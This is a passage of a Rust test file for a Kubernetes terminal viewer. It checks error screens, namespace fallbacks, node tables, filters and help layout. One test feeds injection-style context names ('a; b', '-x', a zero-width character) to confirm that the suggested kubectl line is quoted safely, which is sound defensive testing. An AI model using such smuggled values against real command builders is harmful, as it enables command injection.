        both_show(&app, &["Completed", "Unknown", "CPU ", "Memory ", "Pods "]);
    }

    fn failed(kind: ApiFailure, text: &str) -> App {
        let mut app = blank();
        app.loading = false;
        app.failure = Some(Failure {
            kind,
            text: text.into(),
        });
        app
    }

    #[test]
    fn any_other_failure_is_shown_whole_at_both_sizes() {
        let text = "word ".repeat(80);
        let app = failed(ApiFailure::Other(text.clone()), &text);
        for (width, height) in [(120, 36), (80, 24)] {
            let rows = screen(width, height, &app).join("\n");
            assert_eq!(rows.matches("word").count(), 80, "{rows}");
            assert!(rows.contains("Retrying every 30 s"), "{rows}");
        }
    }

    #[test]
    fn unreachable_draws_the_block_header_state_and_retry_hint_at_both_sizes() {
        let app = failed(ApiFailure::Unreachable, "connection refused");
        for (width, height) in [(120, 36), (80, 24)] {
            let rows = screen(width, height, &app);
            let text = rows.join("\n");
            assert!(rows[0].ends_with("× unreachable "), "{}", rows[0]);
            assert!(text.contains("─ Can't reach the API server ─"));
            assert!(text.contains("k8rs could not connect to https://127.0.0.1:34263"));
            assert!(text.contains("for context kind-k8rs."));
            assert!(text.contains("Retrying every 30 s · last error: connection refused"));
            assert_eq!(
                rows[height as usize - 2].split("  ").next().unwrap(),
                " $ kubectl cluster-info"
            );
            let sep = if width >= WIDE { "   " } else { "  " };
            let keys = format!("  r retry now{sep}? help{sep}q quit");
            assert_eq!(rows[height as usize - 1].trim_end(), keys);
        }
    }

    // What a RoleBinding in one namespace leaves: its pods, and no node.
    fn namespace_user() -> App {
        let mut app = connected();
        app.nodes_error = Some(broken(ApiFailure::Denied, "nodes is forbidden"));
        app.scope = Some("shop".into());
        app.fallback = Some(Fallback {
            namespace: "shop".into(),
            reason: "pods is forbidden".into(),
        });
        app
    }

    fn pick_all_namespaces(app: &mut App, tab: char) {
        press(app, tab);
        // Another namespace first, so that the pick has something to undo.
        app.scope = Some("elsewhere".into());
        press(app, 'n');
        press(app, 'g');
        press_key(app, ratatui::crossterm::event::KeyCode::Enter);
    }

    #[test]
    fn all_namespaces_of_a_namespace_user_stays_the_one_namespace() {
        let mut app = namespace_user();
        app.pods = vec![kind_pod("shop", "worker", "Pending", Health::Waiting)];
        let pods = [
            "ns shop ",
            "─ Pods · namespace shop · 1 ─",
            "$ kubectl get pods -n shop",
        ];
        pick_all_namespaces(&mut app, '3');
        both_show(&app, &pods);
        press(&mut app, '1');
        both_show(&app, &["ns shop "]);
        // A pick on Resources is not one for the pods.
        pick_all_namespaces(&mut app, '6');
        press(&mut app, '3');
        both_show(&app, &pods);
        for tab in ['1', '2', '4', '5'] {
            press(&mut app, tab);
            both_show(&app, &["ns shop "]);
        }
    }

    // Only the pods were refused; another kind may be allowed everywhere.
    #[test]
    fn all_namespaces_on_resources_asks_for_all_also_when_the_pods_were_denied() {
        let mut app = namespace_user();
        pick_all_namespaces(&mut app, '6');
        let asked = app.kind_request.as_ref().unwrap();
        assert_eq!(asked.namespace, None);
        both_show(
            &app,
            &[" · all namespaces ─", "$ kubectl get deployments -A"],
        );
        // The way back is offered without a pod there too.
        app.overview.as_mut().unwrap().namespaces = Err(ApiFailure::Denied);
        app.pods.clear();
        assert_eq!(crate::app::namespaces(&app), ["shop"]);
    }

    #[test]
    fn the_overview_says_why_the_namespaces_are_not_counted() {
        let mut app = connected();
        let mut shows = |failure, narrow: &str, wide: &str| {
            app.overview.as_mut().unwrap().namespaces = Err(failure);
            let line = |width, height| {
                let rows = screen(width, height, &app);
                rows.into_iter()
                    .find(|r| r.contains("Namespaces "))
                    .unwrap()
            };
            let (small, large) = (line(80, 24), line(120, 36));
            assert!(small.contains(narrow), "{small}");
            assert!(large.contains(wide), "{large}");
        };
        let denied = "Namespaces  you may not list them ";
        shows(
            ApiFailure::Denied,
            denied,
            "   you may not list namespaces ",
        );
        shows(
            ApiFailure::Unreachable,
            "could not be read ",
            "could not be read ",
        );
    }

    #[test]
    fn the_overview_of_a_namespace_user_says_that_nodes_are_not_allowed() {
        let mut app = namespace_user();
        both_show(
            &app,
            &[
                "you may not list nodes",
                "● connected",
                "$ kubectl version && kubectl get pods -n shop",
            ],
        );
        for (width, height) in [(80, 24), (120, 36)] {
            let text = screen(width, height, &app).join("\n");
            assert!(!text.contains("0/0") && !text.contains("0 / 0"), "{text}");
        }
        app.nodes_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(&app, &["could not be read", "◌ reconnecting"]);
        let node = json!({"metadata": {"name": "n"},
            "status": {"conditions": [{"type": "Ready", "status": "True"}]}});
        let listed = KindUpdate::Listed(vec![from_value(node).unwrap()]);
        crate::app::apply_nodes(&mut app, listed);
        both_show(&app, &["● connected", "&& kubectl describe nodes &&"]);
        assert!(screen(80, 24, &app).join("\n").contains(" 1/1 "));
        assert!(!screen(80, 24, &app).join("\n").contains("may not list"));
    }

    #[test]
    fn the_overview_counts_a_node_that_stops_being_ready() {
        let mut app = connected();
        let node = |ready: &str| {
            let node = json!({"metadata": {"name": "n"},
                "status": {"conditions": [{"type": "Ready", "status": ready}]}});
            from_value(node).unwrap()
        };
        crate::app::apply_nodes(&mut app, KindUpdate::Listed(vec![node("True")]));
        assert!(screen(80, 24, &app).join("\n").contains(" 1/1 "));
        crate::app::apply_nodes(&mut app, KindUpdate::Applied(node("False")));
        assert!(screen(80, 24, &app).join("\n").contains(" 0/1 "));
    }

    #[test]
    fn the_nodes_tab_says_which_right_is_missing() {
        let mut app = namespace_user();
        app.tab = Tab::Nodes;
        let long = format!("nodes is forbidden: {}", "x".repeat(300));
        app.nodes_error = Some(broken(ApiFailure::Denied, &long));
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            let at = rows.iter().position(|r| r.contains("nodes is forbidden"));
            assert_eq!(
                rows[at.unwrap() + 1].trim_matches(['│', ' ']),
                "",
                "{rows:#?}"
            );
        }
        both_show(
            &app,
            &[
                "a role in one namespace does not allow it.",
                "─ You may not list nodes in the whole cluster ─",
                "nodes is forbidden",
                "Missing permission: list + watch on nodes (core), the whole cluster.",
                "$ kubectl auth can-i list nodes ",
                "● connected",
            ],
        );
        let text = screen(80, 24, &app).join("\n");
        assert!(
            !text.contains("has no nodes") && !text.contains("stale"),
            "{text}"
        );
        both_show(&app, &["r  try again", "  r try again"]);
        assert!(!text.contains("/ filter"), "{text}");
        press(&mut app, '/');
        assert!(!app.typing, "no prompt is drawn here");
        app.nodes_error = Some(broken(ApiFailure::Unreachable, "refused"));
        both_show(&app, &["The nodes could not be read.", "refused"]);
        assert!(!screen(80, 24, &app).join("\n").contains("has no nodes"));
        press(&mut app, '/');
        assert!(!app.typing);
        app.tab = Tab::Problems;
        app.pods_listed = true;
        both_show(
            &app,
            &["Note  Nodes could not be read (refused), so node problems"],
        );
    }

    #[test]
    fn problems_of_a_namespace_user_has_a_note_for_the_nodes_and_no_stale_notice() {
        let mut app = namespace_user();
        app.tab = Tab::Problems;
        app.pods_listed = true;
        both_show(
            &app,
            &[
                "Note  Nodes are denied (403: list + watch), so node problems are not shown.",
                "● connected",
                "$ kubectl get pods -n shop",
            ],
        );
        assert!(!screen(80, 24, &app).join("\n").contains("stale"));
    }

    #[test]
    fn a_denied_start_does_not_promise_a_retry_and_a_login_failure_says_to_log_in() {
        let denied = screen(
            80,
            24,
            &failed(ApiFailure::Denied, "nodes is forbidden: cannot list nodes"),
        );
        let text = denied.join("\n");
        assert!(denied[0].ends_with("× access denied "));
        assert!(text.contains("nodes is forbidden: cannot list nodes"));
        assert!(!text.contains("Retrying every"));
        let login = screen(80, 24, &failed(ApiFailure::LoginExpired, "x")).join("\n");
        assert!(login.contains("Your login has expired"));
        assert!(login.contains("Retrying every 30 s"));
    }

    #[test]
    fn a_user_whose_context_names_no_namespace_is_told_the_line_that_helps() {
        let mut app = failed(ApiFailure::DeniedIn("default".into()), "pods is forbidden");
        app.raw_context = "kind-k8rs".into();
        let line = "kubectl config set-context kind-k8rs --namespace=<namespace>";
        both_show(
            &app,
            &[
                "× access denied",
                "─ You may not list pods here (403 Forbidden) ─",
                "k8rs tried all namespaces, then namespace default.",
                line,
                "then press r",
                "Press r to try again",
            ],
        );
        assert_eq!(dollar(&app), line);
        let text = screen(80, 24, &app).join("\n");
        assert!(!text.contains("Retrying every"), "{text}");
        assert_eq!(text.matches(line).count(), 2, "{text}");
        key(&mut app, ratatui::crossterm::event::KeyCode::Char('C'));
        assert_eq!(app.copy_request.as_deref(), Some(line));
    }

    #[test]
    fn the_line_that_names_the_namespace_goes_to_the_open_context() {
        let denied = || failed(ApiFailure::DeniedIn("default".into()), "no");
        let current = "kubectl config set-context --current --namespace=<namespace>";
        for (name, want) in [
            (
                "a; b",
                "kubectl config set-context 'a; b' --namespace=<namespace>",
            ),
            (
                "-x",
                "kubectl config set-context --namespace=<namespace> -- -x",
            ),
            ("", current),
            ("de\u{200b}v", current),
        ] {
            let mut app = denied();
            app.raw_context = name.into();
            assert_eq!(dollar(&app), want);
        }
        assert_eq!(
            dollar(&in_file(denied(), "dev")),
            "kubectl --kubeconfig /srv/izmir.yaml --context dev config set-context dev \
             --namespace=<namespace>"
        );
        let hidden = in_file(denied(), "de\u{200b}v");
        assert_eq!(
            dollar(&hidden),
            "kubectl --kubeconfig /srv/izmir.yaml config get-contexts"
        );
    }

    #[test]
    fn a_long_line_that_names_the_namespace_is_never_cut_in_the_block() {
        let mut app = failed(ApiFailure::DeniedIn("n".repeat(63)), "no");
        app.kubeconfig = Some(format!("/srv/{}/izmir.yaml", "d".repeat(85)).into());
        app.raw_context = "c".repeat(50);
        for (width, height) in [(80, 24), (120, 36)] {
            let rows = screen(width, height, &app);
            let text = rows[..height as usize - 3].join("\n");
            assert!(text.contains("--namespace=<namespace>"), "{text}");
            assert!(text.contains("Press r to try again"), "{text}");
            assert!(!text.contains('…'), "{text}");
        }
    }

    #[test]
    fn a_login_program_that_gave_no_login_says_what_to_do_and_that_it_waits() {
        let mut app = failed(ApiFailure::LoginNeeded, "x");
        app.context = "dev".into();
        for (width, height) in [(80, 24), (120, 36)] {
            let lines = screen(width, height, &app);
            assert!(lines[0].ends_with("× login expired "), "{}", lines[0]);
            let text = lines.join("\n");
            assert!(text.contains("Login needed. Run this"), "{text}");
            assert!(text.contains("then press r: "), "{text}");
            assert!(text.contains(" kubectl get ns --context dev "), "{text}");
            assert!(!text.contains("Retrying"));
        }
        app.login_wait = true;
        app.loading = true;
        both_show(&app, &["Waiting for the login program…", "◌ loading"]);
        let mut live = connected();
        live.login_lost = true;
        live.width = 80;
        both_show(
            &live,
            &["Login needed. Run", "then press r:", "× login expired"],
        );
    }

    #[test]
    fn a_token_that_is_refused_later_says_what_to_do_over_the_data() {
        let mut live = connected();
        live.width = 80;
        live.tab = Tab::Pods;
        live.pods_error = Some(broken(ApiFailure::LoginExpired, "Unauthorized"));
        both_show(
            &live,
            &[
                "Your login has expired. Log in again",
                "then press r.",
                "× login expired",
                "Pods",
            ],
        );
    }

    #[test]
    fn header_says_loading_while_a_retry_runs_and_reconnecting_when_a_watch_drops() {
        let mut app = failed(ApiFailure::Unreachable, "x");
        app.loading = true;
        assert!(screen(80, 24, &app)[0].ends_with("◌ loading "));
        let mut live = connected();
        let dropped = Failure {
            kind: ApiFailure::Unreachable,
            text: "x".into(),
        };
        live.pods_error = Some(dropped);
        live.nodes_listed = true;
        assert!(screen(80, 24, &live)[0].ends_with("◌ reconnecting "));
        live.nodes_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "nodes is forbidden".into(),
        });
        assert!(screen(80, 24, &live)[0].ends_with("× access denied "));
    }

    #[test]
    fn an_unreadable_object_makes_the_data_incomplete_and_offers_r() {
        let failure = |kind| {
            let text = "x".into();
            Some(Failure { kind, text })
        };
        let mut live = connected();
        live.resources.listed = true;
        live.nodes_listed = true;
        for tab in crate::app::TABS {
            live.tab = tab;
            live.nodes_error = None;
            live.pods_error = failure(ApiFailure::Unreachable);
            assert!(!screen(120, 36, &live)[35].contains("r try again"));
            live.pods_error = failure(ApiFailure::Unreadable);
            let rows = screen(120, 36, &live);
            assert!(rows[0].trim_end().ends_with("◌ data incomplete"), "{tab:?}");
            assert_eq!(rows[35].matches("r try again").count(), 1, "{tab:?}");
            let narrow = screen(80, 24, &live);
            assert!(narrow[23].contains("r try again"), "{tab:?}");
            live.nodes_error = failure(ApiFailure::Unreachable);
            assert!(screen(120, 36, &live)[0].contains("◌ reconnecting"));
            live.nodes_error = failure(ApiFailure::Denied);
            assert!(screen(120, 36, &live)[0].contains("× access denied"));
        }
        live.nodes_error = None;
        live.help = true;
        assert!(!screen(120, 36, &live)[35].contains("r try again"));
    }

    #[test]
    fn an_unreadable_object_of_the_open_tabs_own_list_says_so_there_only() {
        use crate::k8s::{KindUpdate, ReportUpdate, TableRow};
        let unreadable = || Failure {
            kind: ApiFailure::Unreadable,
            text: "x".into(),
        };
        let row = TableRow {
            name: "kept".into(),
            ..TableRow::default()
        };
        let mut live = connected();
        (live.nodes_listed, live.pods_listed) = (true, true);
        live.resources.listed = true;
        live.resources.rows = vec![row];
        live.resources.error = Some(unreadable());
        let failed = KindUpdate::Failed(unreadable());
        live.reports.apply(ReportUpdate::Pdbs(Box::new(failed)));
        for (width, height) in [(120, 36), (80, 24)] {
            for tab in [Tab::Resources, Tab::Analysis] {
                live.tab = tab;
                let rows = screen(width, height, &live);
                assert!(rows[0].trim_end().ends_with("◌ data incomplete"), "{tab:?}");
                let keys = &rows[usize::from(height) - 1];
                assert_eq!(keys.matches("r try again").count(), 1, "{tab:?}: {keys}");
                assert_eq!(rows.join("").contains("kept"), tab == Tab::Resources);
            }
        }
        live.reports = Default::default();
        live.tab = Tab::Analysis;
        let listed = KindUpdate::Listed(vec![]);
        live.reports.apply(ReportUpdate::Pdbs(Box::new(listed)));
        let failed = KindUpdate::Failed(unreadable());
        live.reports.apply(ReportUpdate::Csrs(Box::new(failed)));
        let rows = screen(80, 24, &live);
        assert!(rows[0].contains("◌ data incomplete") && rows[23].contains("r try again"));
        live.reports = Default::default();
        live.tab = Tab::Pods;
        assert!(screen(80, 24, &live)[0].contains("● connected"));
    }

    #[test]
    fn the_open_tabs_own_state_comes_before_data_incomplete() {
        let failure = |kind| {
            let text = "x".into();
            Some(Failure { kind, text })
        };
        let mut live = connected();
        live.jobs_error = failure(ApiFailure::Unreadable);
        live.tab = Tab::Resources;
        assert!(screen(80, 24, &live)[0].contains("◌ loading"));
        live.resources.error = failure(ApiFailure::LoginExpired);
        assert!(screen(80, 24, &live)[0].contains("× login expired"));
        live.resources.error = None;
        live.resources.listed = true;
        assert!(screen(80, 24, &live)[0].contains("◌ data incomplete"));
    }

    #[test]
    fn a_watch_denied_after_loading_says_the_rows_are_stale_on_its_own_tab_only() {
        let mut app = on_pods();
        app.pods_error = Some(Failure {
            kind: ApiFailure::Denied,
            text: "pods is forbidden: cannot watch".into(),
        });
        let rows = screen(80, 24, &app);
        assert!(rows[3].contains("403 Forbidden: pods is forbidden: cannot watch"));
        assert!(rows[4].starts_with("╭─ Pods"));
        app.tab = Tab::Nodes;
        assert!(!screen(80, 24, &app)[3].contains("403"));
    }

    #[test]
    fn a_denied_pod_list_shows_the_reason_and_the_namespace_in_scope() {
        let mut app = on_pods();
        app.scope = Some("shop".into());
        app.fallback = Some(Fallback {
            namespace: "shop".into(),
            reason: "pods is forbidden: User \"dev\" cannot list pods".into(),
        });
        for (width, height) in [(120, 36), (80, 24)] {
            let rows = screen(width, height, &app);
            let text = rows.join("\n");
            assert!(rows[0].contains("scope: ns shop"), "{}", rows[0]);
            assert!(text.contains("─ You may not list pods in all namespaces ─"));
            assert!(text.contains("Kubernetes answered 403 Forbidden: pods is forbidden"));
            assert!(text.contains("Showing namespace shop instead"));
            assert!(text.contains("kubectl auth can-i list pods --all-namespaces"));
            assert!(text.contains("─ Pods · namespace shop"));
        }
    }

    fn kind_node(name: &str) -> NodeRow {
        NodeRow {
            name: name.into(),
            ready: true,
            status: "Ready".into(),
            roles: "control-plane".into(),
            created: Some(Timestamp::UNIX_EPOCH),
            version: "v1.37.0".into(),
            internal_ip: "172.18.0.2".into(),
            external_ip: "<none>".into(),
            os_image: "Debian GNU/Linux 13 (trixie)".into(),
            kernel: "7.3.8-1-cachyos (amd64)".into(),
            runtime: "containerd://2.3.4".into(),
            ..NodeRow::default()
        }
    }

    fn on_nodes(nodes: Vec<NodeRow>) -> App {
        let mut app = connected();
        app.now = Timestamp::from_second(300).unwrap();
        app.tab = Tab::Nodes;
        app.nodes = nodes;
        app
    }

    #[test]
    fn nodes_table_hides_columns_from_the_right_and_names_them() {
        let mut app = on_nodes(vec![kind_node("k8rs-control-plane")]);
        app.pods_listed = true;
        let wide = screen(120, 36, &app);
        assert!(wide[3].starts_with("╭─ Nodes · 1/1 ready ─"));
        assert!(wide[4].starts_with("│ NAME               STATUS ROLES         AGE VERSION"));
        assert!(wide[4].contains("EXTERNAL-IP OS-IMAGE        KERNEL-VERSION "));
        assert!(!wide[4].contains("CONTAINER-RUNTIME"));
        assert!(wide[5].starts_with("│▶k8rs-control-plane Ready  control-plane 5m  v1.37.0"));
        assert!(wide[5].contains("Debian GNU/Lin… 7.3.8-1-cachyos (amd64)"));
        assert!(wide[6].starts_with("│ → CONTAINER-RUNTIME: Enter, or a terminal"));
        assert_eq!(
            wide[35].trim_end(),
            "  d describe   y YAML   ⏎ detail   j/k move   / filter   P pods   ? help   q quit"
        );
        let narrow = screen(80, 24, &app);
        assert_eq!(
            narrow[4],
            "│ NAME               STATUS ROLES         AGE VERSION INTERNAL-IP EXTERNAL-IP  │"
        );
        assert!(
            narrow[6].starts_with("│ → OS-IMAGE, KERNEL-VERSION, CONTAINER-RUNTIME: Enter, or ≥ ")
        );
        assert_eq!(
            narrow[22].trim_end(),
            " $ kubectl get nodes -o wide                                     kubectl parity"
        );
    }

    fn three_nodes(filter: &str) -> App {
        let mut app = on_nodes(
            ["k8rs-control-plane", "worker-1", "worker-2"]
                .map(kind_node)
                .into(),
        );
        app.nodes[1].ready = false;
        press(&mut app, '/');
        for c in filter.chars() {
            press(&mut app, c);
        }
        app
    }

    #[test]
    fn the_node_filter_counts_matches_and_greps_and_keeps_the_columns() {
        let mut app = three_nodes("er-2");
        let rows = screen(80, 24, &app);
        let all = rows.join("\n");
        assert!(
            rows[3].starts_with("╭─ Nodes · 1 of 3 match · 2/3 ready ─"),
            "{all}"
        );
        assert!(!rows[3].contains("/ filter"), "{all}");
        assert!(
            rows[4].starts_with("│ NAME               STATUS ROLES "),
            "{all}"
        );
        assert!(rows[5].starts_with("│▶worker-2           Ready "), "{all}");
        assert!(rows[6].starts_with("│ → OS-IMAGE"), "{all}");
        assert!(rows[19].starts_with("│ / er-2█ "), "{all}");
        assert!(rows[22].starts_with(" $ kubectl get nodes -o wide | grep -i er-2 "));
        assert_eq!(
            rows[23].trim_end(),
            "  type to filter  ⏎ keep filter  esc clear  ↑↓ move"
        );
        let wide = screen(120, 36, &app);
        assert!(wide[3].ends_with("─ / filter ─╮"), "{}", wide[3]);
        enter(&mut app);
        assert!(screen(80, 24, &app)[19].starts_with("│ / er-2  "));
        enter(&mut app);
        let rows = screen(80, 24, &app);
        assert!(rows[22].starts_with(" $ kubectl describe node worker-2 "));
        assert!(rows.join("\n").contains("╭─ Node · worker-2 ─"));
    }

    #[test]
    fn a_node_filter_without_a_match_says_so_and_names_the_way_back() {
        for (w, h) in [(120, 36), (80, 24)] {
            let rows = screen(w, h, &three_nodes("zzz"));
            let all = rows.join("\n");
            assert!(all.contains("Nodes · 0 of 3 match · 2/3 ready"), "{all}");
            assert!(all.contains("No node name contains \"zzz\"."), "{all}");
            assert!(all.contains("esc  clear the filter"), "{all}");
            assert!(all.contains("│ / zzz█ "), "{all}");
            assert!(rows[4].starts_with("│ NAME               STATUS "), "{all}");
            assert!(!all.contains("→ ") && !all.contains("no nodes"), "{all}");
        }
    }

    fn typed_filter(tab: Tab, text: &str) -> App {
        let mut app = on_nodes(vec![kind_node("k8rs-control-plane")]);
        app.pods = on_pods().pods;
        app.tab = tab;
        press(&mut app, '/');
        for c in text.chars() {
            press(&mut app, c);
        }
        app
    }

    #[test]
    fn a_label_filter_says_what_it_did_not_find_and_shows_l_in_the_command() {
        for (tab, kind, list) in [
            (Tab::Pods, "pod", "get pods -A"),
            (Tab::Nodes, "node", "get nodes -o wide"),
        ] {
            for (text, line, hint, end) in [
                (
                    "app=we",
                    "has the label app=we.",
                    "A label needs its whole value: app=web.",
                    "-l app=we ",
                ),
                (
                    "app=we,tier!=db",
                    "matches app=we,tier!=db.",
                    "A label needs its whole value: app=web.",
                    "-l 'app=we,tier!=db' ",
                ),
            ] {
                let all = screen(80, 24, &typed_filter(tab, text)).join("\n");
                assert!(all.contains(&format!("No {kind} {line}")), "{all}");
                assert!(all.contains(hint), "{all}");
                assert!(all.contains("esc  clear the filter"), "{all}");
                assert!(all.contains(&format!(" $ kubectl {list} {end}")), "{all}");
            }
            let all = screen(80, 24, &typed_filter(tab, "=web")).join("\n");
            assert!(all.contains(" Write a label as key=value. "), "{all}");
            assert!(all.contains("esc  clear the filter"), "{all}");
            assert!(!all.contains("whole value"), "{all}");
        }
    }

    #[test]
    fn a_filter_of_only_unequal_labels_does_not_ask_for_a_whole_value() {
        for (tab, kind) in [(Tab::Pods, "pod"), (Tab::Nodes, "node")] {
            let mut app = typed_filter(tab, "app!=web");
            let web = || [("app".to_owned(), "web".to_owned())].into();
            app.pods.iter_mut().for_each(|p| p.labels = web());
            app.nodes.iter_mut().for_each(|n| n.label_map = web());
            let all = screen(80, 24, &app).join("\n");
            assert!(
                all.contains(&format!("No {kind} matches app!=web.")),
                "{all}"
            );
            assert!(all.contains("esc  clear the filter"), "{all}");
            assert!(!all.contains("whole value"), "{all}");
        }
    }

    #[test]
    fn a_long_filter_shows_its_end_while_it_is_typed_and_its_start_once_kept() {
        let long = "app.kubernetes.io/name=ingress-nginx,app.kubernetes.io/component=controller";
        for tab in [Tab::Pods, Tab::Nodes] {
            let mut app = typed_filter(tab, &format!("{long},tier=db"));
            let row = screen(80, 24, &app)[19].clone();
            assert!(row.starts_with("│ / …"), "{row}");
            assert!(row.contains("component=controller,tier=db█"), "{row}");
            enter(&mut app);
            let row = screen(80, 24, &app)[19].clone();
            assert!(row.starts_with("│ / app.kubernetes.io/name="), "{row}");
            assert!(row.contains('…') && !row.contains("tier"), "{row}");
        }
    }

    #[test]
    fn the_empty_prompt_says_that_it_takes_a_name_or_a_label() {
        for tab in [Tab::Pods, Tab::Nodes] {
            let rows = screen(80, 24, &typed_filter(tab, ""));
            let want = "│ / █ a name, or a label: app=web  ";
            assert!(rows[19].starts_with(want), "{}", rows[19]);
            let rows = screen(80, 24, &typed_filter(tab, "a"));
            assert!(rows[19].starts_with("│ / a█    "), "{}", rows[19]);
        }
    }

    #[test]
    fn the_node_prompt_is_drawn_over_an_empty_cluster_too() {
        let mut app = on_nodes(vec![]);
        press(&mut app, '/');
        let all = screen(80, 24, &app).join("\n");
        assert!(all.contains("This cluster has no nodes."), "{all}");
        assert!(all.contains("│ / █ "), "{all}");
    }

    #[test]
    fn a_long_node_list_keeps_the_last_match_above_the_prompt() {
        let many = (0..40).map(|i| kind_node(&format!("node-{i:02}")));
        let mut app = on_nodes(many.collect());
        press(&mut app, '/');
        press(&mut app, 'n');
        enter(&mut app);
        press(&mut app, 'G');
        let rows = screen(80, 24, &app);
        let all = rows.join("\n");
        assert!(rows[17].starts_with("│▶node-39 "), "{all}");
        assert!(rows[18].starts_with("│ → OS-IMAGE"), "{all}");
        assert!(rows[19].starts_with("│ / n "), "{all}");
    }

    #[test]
    fn enter_on_a_node_draws_its_detail_popup_and_describe_command() {
        let mut app = on_nodes(vec![kind_node("a"), kind_node("k8rs-control-plane")]);
        app.selected = 1;
        app.detail = true;
        for (w, h) in [(120, 36), (80, 24)] {
            let rows = screen(w, h, &app);
            let all = rows.join("\n");
            assert!(all.contains("╭─ Node · k8rs-control-plane ─"), "{all}");
            assert!(all.contains("Conditions  ✓ Ready   ✓ no memory, disk or PID pressure"));
            assert!(all.contains("Taints      none"));
            assert!(all.contains(" esc close ─╯"));
            let h = usize::from(h);
            assert!(rows[h - 2].starts_with(" $ kubectl describe node k8rs-control-plane"));
            assert!(rows[h - 1].starts_with("  esc close"));
        }
    }

    #[test]
    fn the_node_popup_leaves_the_row_of_the_first_node_visible() {
        let mut app = on_nodes(vec![kind_node("k8rs-control-plane")]);
        app.detail = true;
        for (w, h) in [(120, 36), (80, 24)] {
            let rows = screen(w, h, &app);
            let all = rows.join("\n");
            assert!(rows[5].starts_with("│▶k8rs-control-plane Ready"), "{all}");
            assert!(all.contains("Kernel      7.3.8-1"), "{all}");
        }
    }

    #[test]
    fn nodes_tab_shows_an_empty_cluster_and_a_scrollbar_when_rows_overflow() {
        let empty = screen(80, 24, &on_nodes(vec![]));
        assert!(empty[3].starts_with("╭─ Nodes · 0/0 ready ─"));
        assert!(
            empty
                .iter()
                .any(|r| r.contains("This cluster has no nodes."))
        );
        let many = (0..40)
            .map(|i| kind_node(&format!("node-{i:02}")))
            .collect();
        let rows = screen(80, 24, &on_nodes(many));
        let right: String = rows[4..20]
            .iter()
            .map(|r| r.chars().last().unwrap())
            .collect();
        assert!(right.chars().any(|c| c != '│'), "{right}");
    }

    #[test]
    fn shows_kubectl_parity_when_the_command_fits() {
        let mut app = blank();
        app.tab = Tab::Pods;
        let rows = screen(80, 24, &app);
        assert!(rows[22].trim_end().ends_with(PARITY));
    }

    // The rows between the popup's borders, at the size given.
    fn help_rows(app: &mut App, width: u16, height: u16) -> Vec<String> {
        app.help = true;
        let rows = screen(width, height, app);
        app.help = false;
        let top = rows.iter().position(|r| r.contains("╭─ Keys ─")).unwrap();
        let left = rows[top].split("╭─ Keys ─").next().unwrap().chars().count();
        let inside = |r: &String| r.chars().skip(left + 1).take(52).collect::<String>();
        rows[top + 1..]
            .iter()
            .take_while(|r| r.chars().nth(left) == Some('│'))
            .map(|r| inside(r).trim_end().to_owned())
            .collect()
    }

    // The own group's title and its keys, after checking that no size cuts a line.
    fn help_group(app: &mut App) -> (String, Vec<String>) {
        let narrow = help_rows(app, 80, 24);
        let wide = help_rows(app, 120, 36);
        let of_wide: Vec<&String> = wide.iter().filter(|r| !r.is_empty()).collect();
        assert_eq!(
            narrow.iter().collect::<Vec<_>>(),
            of_wide[..of_wide.len() - 2]
        );
        assert!(of_wide[of_wide.len() - 1].contains("The $ line shows the same view as kubectl."));
        let at = narrow.iter().position(|r| r.contains("? · q")).unwrap() + 1;
        let title = narrow.get(at).map_or("", |r| r.trim()).to_owned();
        let key = |r: &String| r.trim().split("  ").next().unwrap_or("").to_owned();
        (title, narrow.iter().skip(at + 1).map(key).collect())
    }

    #[test]
    fn help_over_pods_is_drawn_as_designed_at_80x24() {
        assert_eq!(
            help_rows(&mut on_pods(), 80, 24),
            [
                "  Everywhere",
                "  1-6 · Tab         switch tab",
                "  j k · ↑ ↓ · g G   move · first / last row",
                "  x · :             switch context · go to a kind",
                "  r · C · Y         try again · copy $ line · name",
                "  ? · q             help · quit",
                "  On Pods",
                "  Enter             open detail",
                "  Esc               close popup / clear filter",
                "  /                 filter by name or label",
                "  n                 pick namespace, or all",
                "  b                 sort by restarts or age",
                "  l                 logs of the selected pod",
                "  d · y             describe · YAML",
            ]
        );
    }

    #[test]
    fn help_adds_blank_lines_and_the_note_only_where_they_fit() {
        let wide = help_rows(&mut on_pods(), 120, 36);
        assert_eq!(wide.iter().filter(|r| r.is_empty()).count(), 4);
        assert!(wide.iter().any(|r| r.contains("k8rs only reads.")));
        assert_eq!(
            help_rows(&mut on_pods(), 120, 24),
            help_rows(&mut on_pods(), 80, 24)
        );
    }

    #[test]
    fn the_key_line_names_the_help_keys_on_a_tab_and_in_every_view() {
        let mut app = on_logs(&["crash"], 36);
        for view in ['?', 'l', 'd', 'y'] {
            (app.log, app.describe, app.yaml) = (None, None, None);
            press(&mut app, view);
            app.help = true;
            let rows = screen(120, 36, &app);
            assert_eq!(rows[35].trim_end(), "  ? close help   q quit", "{view}");
            app.help = false;
        }
    }

    fn broken(kind: ApiFailure, text: &str) -> Failure {
        Failure {
            kind,
            text: text.into(),
        }
    }

    fn budgets(app: &mut App, update: KindUpdate<PodDisruptionBudget>) {
        let id = app.reports.id;
        crate::app::apply_reports(app, id, ReportUpdate::Pdbs(Box::new(update)));
        refresh_reports(app);
    }

    fn drain_pod(name: &str, app: &str, node: &str, owner: &str) -> Pod {
        let owner = json!({"apiVersion": "apps/v1", "kind": owner, "name": "o", "uid": "o",
            "controller": !owner.is_empty()});
        from_value(
            json!({"metadata": {"name": name, "namespace": "lab", "uid": name,
            "labels": {"app": app}, "ownerReferences": [owner]},
            "spec": {"nodeName": node, "containers": []}, "status": {"phase": "Running"}}),
        )
        .unwrap()
    }

    fn web_budget() -> PodDisruptionBudget {
        from_value(json!({"metadata": {"name": "web", "namespace": "lab"},
            "spec": {"selector": {"matchLabels": {"app": "web"}}},
            "status": {"disruptionsAllowed": 0}}))
        .unwrap()
    }

    // `n0` and `n1`, both ready; `n0` can be cordoned.
    fn drain_nodes_listed(n0_cordoned: bool) -> KindUpdate<k8s_openapi::api::core::v1::Node> {
        let node = |name: &str, cordoned: bool| {
            json!({"metadata": {"name": name}, "spec": {"unschedulable": cordoned},
                "status": {"conditions": [{"type": "Ready", "status": "True"}]}})
        };
        let nodes = json!([node("n0", n0_cordoned), node("n1", false)]);
        KindUpdate::Listed(from_value(nodes).unwrap())
    }

    // `n1` holds a pod of a full budget, one on its own, one that can move and a DaemonSet's.
    fn on_drain() -> App {
        let mut app = connected();
        press(&mut app, '5');
        crate::app::apply_nodes(&mut app, drain_nodes_listed(false));
        let pods = vec![
